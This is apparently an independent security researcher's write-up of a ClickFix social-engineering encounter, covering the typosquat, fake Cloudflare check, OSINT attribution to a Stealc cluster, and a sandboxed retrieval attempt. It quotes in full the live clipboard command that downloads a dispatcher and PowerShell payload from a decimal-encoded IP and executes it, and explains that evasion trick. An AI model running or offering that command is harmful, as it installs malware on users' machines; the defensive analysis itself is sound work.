# The-Missing-Vector

> A ClickFix lure walked through typosquatting, a fake Cloudflare gate, and a decimal-encoded IP — and an already-documented malware cluster was waiting on the other end.

## Overview

This repo documents a first-hand encounter with a live ClickFix social-engineering attack: the typosquat that delivered it, the fake verification page that staged a malicious command on the clipboard, a static breakdown of that command, and a controlled attempt to retrieve the staged payload for analysis. It also covers the OSINT work that followed — cross-referencing the infrastructure against existing public threat intelligence, resolving a geolocation discrepancy between two reputation sources, and comparing what was found here against what's already documented elsewhere.

The investigation's main finding isn't the malware itself — the staged payload was never recovered. It's that existing public reporting on this exact infrastructure cluster (a Stealc-delivering ClickFix kit, cross-referenced on ThreatFox) documents everything from the clipboard command onward, but nothing about how a victim actually reaches the lure. This investigation supplies that missing front half: the typosquat, the traffic-distribution redirect, and the disguised verification page — the piece collaborative threat intel feeds structurally don't capture, because they're built from submitted artifacts, not from watching a real encounter happen.

## Investigation Timeline

### 1. Encounter — typosquat to fake verification

A one-character typo (`streamex.ws` intended, `streamx.ws` visited) triggered an immediate redirect to:

```
https://1vlzm.corefutureforge.surf/?XHjidyawp9ZhzXPXX2x2FqgLQ
```

a page disguised as a Cloudflare "verify you're human" check. The page's instructions were to open `cmd` and paste a command — but the command was already sitting on the clipboard before any instruction was read, placed there by the page itself. Chrome on Windows, 1:40 PM. The command was pasted into `cmd` but never executed.

### 2. Static command analysis

```
Victim intent: visit streamex.ws
        |
        v  (single-character typo)
streamx.ws  --> immediate redirect
        |
        v
https://1vlzm.corefutureforge.surf/?XHjidyawp9ZhzXPXX2x2FqgLQ
(fake Cloudflare "verify you're human" page)
        |
        v  (page JS auto-copies command to clipboard on load)
Victim opens cmd, pastes command -- does NOT press Enter
        |
        v  (everything below: static analysis only, nothing executed)
set "__VSCMD_WIN_64BIT=true"   <- decoy env var, unused by anything downstream
        |
        v
cd %tmp%
        |
        v
curl.exe -sLo hit.txt    http://93.94.52.142/995?SVIeYg   (decimal-IP, no scheme)
curl.exe -sLo Z166.ps1   http://93.94.52.142/996?SVIeYg   (decimal-IP, no scheme)
        |
        v  (retrieval attempt: Kali + VMware NAT + VPN, ~27s after host encounter)
HTTP/1.1 404 Not Found   (both endpoints)
        |
        v
for /f "delims=" %i in (hit.txt) do %i   <-- dispatcher never reached; token already dead
```

The captured clipboard command:

```
set "__VSCMD_WIN_64BIT=true"&& cd %tmp%& curl.exe -sLo %tmp%\hit.txt 1566454926/995?SVIeYg&& curl.exe -sLo %tmp%\Z166.ps1 1566454926/996?SVIeYg&& for /f "delims=" %i in (hit.txt) do %i
```

| Fragment | Function |
|---|---|
| `set "__VSCMD_WIN_64BIT=true"` | Decoy. Matches Visual Studio's own build-environment variable name; read by nothing later in the chain. Exists to look like legitimate dev tooling and to break exact-string IOC matching. |
| `cd %tmp%&` | Single `&` here only — the rest of the chain uses `&&`. Runs regardless of whether `cd` succeeds; likely builder-template output rather than hand-written. |
| `1566454926` | Decimal-encoded IPv4. `1566454926` → hex `0x5D5E348E` → bytes `5D.5E.34.8E` → **`93.94.52.142`**. curl defaults to `http://` with no scheme given and resolves a bare decimal integer as an IP, same as most browsers — a long-standing evasion trick against domain-based blocklists and casual inspection. |
| `curl.exe -sLo ... /995` / `/996` | Silent, follow-redirects, write-to-file fetch of two files: `hit.txt` (dispatcher) and `Z166.ps1` (PowerShell payload). Plain HTTP, no TLS. |
| `for /f "delims=" %i in (hit.txt) do %i` | Executes `hit.txt` line by line. The actual instruction never appears in the pasted text — it's fetched and generated server-side per request, which is why static analysis of the clipboard text alone can't determine final behavior. |

### 3. OSINT cross-reference and cluster attribution

`93.94.52.142` sits in the same `/24` as infrastructure already reported on ThreatFox (abuse.ch):

| | This encounter | [ThreatFox IOC 2031300](https://threatfox.abuse.ch/ioc/2031300/) ("Virus7") | [ThreatFox IOC 2048007](https://threatfox.abuse.ch/ioc/2048007/) ("Virus12") |
|---|---|---|---|
| IP | 93.94.52.142 | 93.94.52.29 | 93.94.52.124 |
| First seen | 2026-12-01 (this encounter) | 2026-11-16 | 2026-11-24 |
| Command template | identical structure | identical structure | identical structure |
| Dispatcher naming | `hit.txt` / `Z166.ps1` | `crandle.txt` / `Z797.ps1` | `vangle.txt` / `Z570.ps1` |
| Malware tag | — (payload not recovered) | Stealc | Stealc |
| ASN | AS215540 (GCS-AS) | AS215540 (GCS-AS) | AS215540 (GCS-AS) |
| Prior ThreatFox record | **none at time of writing** | reported | reported |

The command template — the decoy environment variable, the decimal-IP encoding, the `.txt`-then-`.ps1` two-stage fetch, the `for /f` dispatcher trick — matches both prior reports structurally, differing only in the generated filenames and IP within the same `/24`. `93.94.52.142` has no existing ThreatFox entry, making it a fresh, previously unreported member of an active cluster.

### 4. The gap in existing public intel

Both prior ThreatFox reports open at **"Layer 0 — Initial CMD Delivery"**, starting from an already-captured clipboard command. Neither documents how a victim would have arrived at the page in the first place — no typosquat, no redirect chain, no mention of the fake-verification front end. That's consistent with how most IOC sharing works: built from submitted artifacts (a sandbox detonation, a memory image, a forwarded command), not from live observation of a real encounter. The typosquat → traffic-distribution redirect → disguised Cloudflare page chain documented here is the piece that record is missing.

### 5. Controlled retrieval attempt

Retrieval was deliberately run from Kali, not the Windows VM used for the initial encounter — Linux has no native capability to execute `.ps1` files or interpret the `for /f` dispatcher trick, removing any accidental-execution surface entirely. Setup: isolated VMware VM, clean snapshot, NAT networking through a VPN, Wireshark capturing before any request was sent. The two files were fetched by replicating the original `curl.exe` invocations exactly — no header spoofing, since the kit's own script uses curl's default signature and there was nothing to blend in with by changing it.

### 6. PCAP evidence
<img width="1274" height="425" alt="Screenshot 2026-12-01 161040" src="https://github.com/user-attachments/assets/83f29d00-e3d7-4bd0-bdf2-fe0080817420" />


| Request | Time offset | Result |
|---|---|---|
| `GET /995?SVIeYg` | t+0s | Full TCP handshake, `HTTP/1.1 404 Not Found`, graceful FIN close |
| `GET /996?SVIeYg` | t+27s (new TCP session) | Full TCP handshake, `HTTP/1.1 404 Not Found`, graceful FIN close |

Both requests completed cleanly rather than timing out or being refused — the host at `93.94.52.142` is live and intentionally serving 404s for these two paths. That's consistent with a single-use or short-TTL staging slot: the token (`?SVIeYg`) was almost certainly consumed the moment it was issued during the original encounter, so by the time of this retrieval attempt the dispatcher and payload endpoints were already dead. One of the prior ThreatFox reports notes the same behavior independently — a missing content file on one of its two delivery endpoints.

### 7. Attribution discrepancy — IP geolocation

AbuseIPDB geolocates `93.94.52.142` to Germany, tagged Data Center/Web Hosting. ThreatFox's existing entries for sibling IPs in the same `/24` tag the country as Russia. Both are consistent with how the owning ASN operates, not a factual error on either tool's part:

**AS215540 ("GCS-AS")** is a RIPE-registered autonomous system belonging to **Global Connectivity Solutions LLP**, legally registered in the United Kingdom. The ASN doesn't operate as a single regional ISP — it re-leases and announces IP blocks across multiple countries; routine lookups on other prefixes under the same ASN resolve to Germany, the Netherlands, Spain, and France. A /24 under a brokered ASN like this can plausibly carry different country tags across different GeoIP providers (AbuseIPDB vs. whatever feed ThreatFox's reporter used) depending on which downstream lease or historical announcement each provider's database last observed.

**Conclusion:** treat the "country" field as unreliable for this ASN specifically, and anchor attribution on the ASN/organization identity instead. The GeoIP disagreement itself is a mild secondary indicator of leased, reseller-style hosting rather than a directly-operated regional network — the kind of infrastructure pattern that shows up repeatedly around disposable ClickFix delivery nodes.

## Why This Matters

Public threat-intel reporting is built from whatever artifact surfaced — a submitted command, a sandbox detonation, a memory image — not from the full kill chain as a victim experienced it. The absence of an arrival vector in existing reporting on this cluster isn't a flaw in that work; it's a structural blind spot in how most IOC sharing happens. A real encounter can supply exactly the piece a collaborative feed doesn't have, even when the payload itself is never recovered.

Limits: this is a single, uncorroborated sample at time of writing. The AES keys and C2 domains documented in the sibling ThreatFox reports belong to different sample builds and are not assumed to apply to this instance — they're included here only as a structural reference for what the deeper layers of this kit look like. Family attribution for this specific IP rests on infrastructure and command-template similarity to the reported cluster, not on hashing an actual recovered payload.

## Key Conceptual Anchors

- Decimal-IP encoding in a `curl`/browser context is a live, low-effort evasion technique against domain-based blocklists and human inspection — it's not an edge case, it's standard tooling in current ClickFix kits.
- A ClickFix command's pasted text is often just the entry point; the actual malicious instruction can be generated server-side per request and never appears in what the victim sees.
- Single-use or short-TTL tokens on staging endpoints mean a delayed retrieval attempt — even by hours — can find live infrastructure serving a dead token. A clean 404 after a full TCP handshake is a meaningfully different result from a timeout, and worth distinguishing in any writeup.
- Public IOC databases document what was submitted, not necessarily the full attack chain — a gap in a professional report is often a structural limitation of how the data was sourced, not a gap in the analyst's work.
- GeoIP country fields disagree more often on brokered/reseller ASN space than on directly-operated networks; disagreement itself is a weak signal worth noting, not a contradiction that needs forcing into a single answer.
- A chain doesn't need to succeed, and a payload doesn't need to be recovered, for the investigation to produce a real, citable finding.

*This is independent security research, run in parallel to the ongoing AI Security Engineering Roadmap rather than part of its weekly sequence.*
